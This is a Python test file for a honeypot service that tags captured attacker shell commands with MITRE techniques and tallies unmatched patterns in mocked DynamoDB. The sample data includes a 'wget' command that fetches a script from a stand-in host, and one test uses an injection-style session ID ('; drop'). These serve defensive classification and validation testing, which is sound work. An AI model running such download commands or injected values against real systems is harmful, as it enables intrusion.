"""Tests for hp-attack-rules' handler, against fake DynamoDB (moto).

Run from the repo root:  python -m pytest services/attack-rules
"""

from __future__ import annotations

import sys
from pathlib import Path

import boto3
import pytest
from boto3.dynamodb.conditions import Key
from moto import mock_aws

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

import handler
import rules

SESSION = "euw1-3f9a1c2b7d4e"
IP = "203.0.113.45"


@pytest.fixture
def tables(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-east-1")
    with mock_aws():
        handler._dynamodb = None
        db = boto3.resource("dynamodb")
        # Same keys and index as infra/live/hub/tables.
        db.create_table(
            TableName="hp-events",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[
                {"AttributeName": "session_id", "KeyType": "HASH"},
                {"AttributeName": "event_key", "KeyType": "RANGE"},
            ],
            AttributeDefinitions=[
                {"AttributeName": "session_id", "AttributeType": "S"},
                {"AttributeName": "event_key", "AttributeType": "S"},
            ],
        )
        db.create_table(
            TableName="hp-unmatched",
            BillingMode="PAY_PER_REQUEST",
            KeySchema=[
                {"AttributeName": "pattern_hash", "KeyType": "HASH"},
                {"AttributeName": "item", "KeyType": "RANGE"},
            ],
            AttributeDefinitions=[
                {"AttributeName": "pattern_hash", "AttributeType": "S"},
                {"AttributeName": "item", "AttributeType": "S"},
                {"AttributeName": "kind", "AttributeType": "S"},
                {"AttributeName": "count", "AttributeType": "N"},
            ],
            GlobalSecondaryIndexes=[
                {
                    "IndexName": "by-count",
                    "KeySchema": [
                        {"AttributeName": "kind", "KeyType": "HASH"},
                        {"AttributeName": "count", "KeyType": "RANGE"},
                    ],
                    "Projection": {"ProjectionType": "ALL"},
                }
            ],
        )
        yield db
        handler._dynamodb = None


def _put_session(db, session_id, commands, extra=()):
    table = db.Table("hp-events")
    for i, command in enumerate(commands):
        ts = f"2026-12-01T08:15:{i:02d}.000000Z"
        table.put_item(
            Item={
                "session_id": session_id,
                "event_key": f"{ts}#cowrie.command.input#{i:08x}",
                "eventid": "cowrie.command.input",
                "ts": ts,
                "src_ip": IP,
                "data": {"input": command},
                "schema_version": 1,
            }
        )
    for i, (eventid, data) in enumerate(extra):
        ts = f"2026-12-01T08:14:{i:02d}.000000Z"
        table.put_item(
            Item={
                "session_id": session_id,
                "event_key": f"{ts}#{eventid}#{i:08x}",
                "eventid": eventid,
                "ts": ts,
                "data": data,
            }
        )


def _summary(db, pattern):
    return (
        db.Table("hp-unmatched")
        .get_item(Key={"pattern_hash": rules.pattern_hash(pattern), "item": "summary"})
        .get("Item")
    )


def _coverage(db):
    return (
        db.Table("hp-unmatched")
        .get_item(Key={"pattern_hash": "_coverage", "item": "summary"})
        .get("Item")
    )


def test_tags_a_session_and_records_unmatched(tables):
    _put_session(
        tables,
        SESSION,
        ["uname -a", "wget http://198.51.100.7/x.sh", "echo hello", "enable"],
        extra=[("cowrie.login.success", {"username": "root"})],
    )
    out = handler.handler({"session_id": SESSION, "src_ip": IP, "sensor": "euw1"}, None)

    assert {t["id"] for t in out["techniques"]} == {"T1078", "T1082", "T1105"}
    assert (
        out["commands_total"] == 4
        and out["commands_matched"] == 2
        and out["unmatched_count"] == 2
    )
    assert out["technique_points"] == 2 + 10  # T1082 + T1105; T1078 adds no points

    hello = _summary(tables, "echo hello")
    assert hello["count"] == 1 and hello["ip_count"] == 1 and hello["kind"] == "pattern"
    assert (
        hello["pattern"] == "echo hello" and hello["first_seen"] == hello["last_seen"]
    )
    cov = _coverage(tables)
    assert (
        cov["matched_commands"] == 2
        and cov["total_commands"] == 4
        and "kind" not in cov
    )


def test_a_retry_changes_nothing(tables):
    _put_session(tables, SESSION, ["echo hello", "uname"])
    event = {"session_id": SESSION, "src_ip": IP}
    first = handler.handler(event, None)
    before = tables.Table("hp-unmatched").scan()["Items"]
    second = handler.handler(event, None)
    after = tables.Table("hp-unmatched").scan()["Items"]
    assert first == second
    assert sorted(map(str, before)) == sorted(map(str, after))


def test_counts_sessions_and_distinct_ips(tables):
    sessions = {
        "euw1-000000000001": IP,
        "euw1-000000000002": IP,
        "aps1-000000000003": "198.51.100.9",
    }
    for session_id, ip in sessions.items():
        _put_session(
            tables, session_id, ["echo hello", "echo hello"]
        )  # twice in one session: counted once
        handler.handler({"session_id": session_id, "src_ip": ip}, None)

    hello = _summary(tables, "echo hello")
    assert hello["count"] == 3 and hello["ip_count"] == 2
    assert _coverage(tables)["total_commands"] == 6

    top = tables.Table("hp-unmatched").query(
        IndexName="by-count",
        KeyConditionExpression=Key("kind").eq("pattern"),
        ScanIndexForward=False,
    )
    assert top["Items"][0]["pattern"] == "echo hello"


def test_variants_count_as_one_pattern(tables):
    _put_session(tables, "use1-00000000000a", ["echo 0123456789abcdef0123"])
    _put_session(tables, "use1-00000000000b", ["echo fedcba98765432100000"])
    for session_id in ("use1-00000000000a", "use1-00000000000b"):
        handler.handler({"session_id": session_id, "src_ip": IP}, None)
    assert _summary(tables, "echo <BLOB>")["count"] == 2


def test_no_commands_writes_nothing(tables):
    _put_session(tables, SESSION, [], extra=[("cowrie.login.failed", {})] * 1)
    out = handler.handler({"session_id": SESSION, "src_ip": IP}, None)
    assert out["commands_total"] == 0
    assert tables.Table("hp-unmatched").scan()["Count"] == 0


def test_bad_ip_still_counts_the_session_but_not_an_ip(tables):
    _put_session(tables, SESSION, ["echo hello"])
    handler.handler({"session_id": SESSION, "src_ip": "not-an-ip"}, None)
    hello = _summary(tables, "echo hello")
    assert hello["count"] == 1 and "ip_count" not in hello


@pytest.mark.parametrize(
    "session_id", ["", "xx-123", "euw1-ZZZ", "euw1-" + "a" * 40, "euw1-abc; drop"]
)
def test_invalid_session_ids_are_refused(tables, session_id):
    with pytest.raises(ValueError):
        handler.handler({"session_id": session_id, "src_ip": IP}, None)


def test_event_limit(tables, monkeypatch):
    monkeypatch.setattr(handler, "MAX_EVENTS", 3)
    _put_session(tables, SESSION, ["ls", "ps", "id", "whoami", "uname"])
    assert (
        handler.handler({"session_id": SESSION, "src_ip": IP}, None)["commands_total"]
        == 3
    )


def test_unexpected_dynamodb_errors_propagate(tables, monkeypatch):
    monkeypatch.setattr(handler, "UNMATCHED_TABLE", "no-such-table")
    _put_session(tables, SESSION, ["echo hello"])
    with pytest.raises(Exception):  # noqa: B017 - any AWS error must reach Step Functions
        handler.handler({"session_id": SESSION, "src_ip": IP}, None)
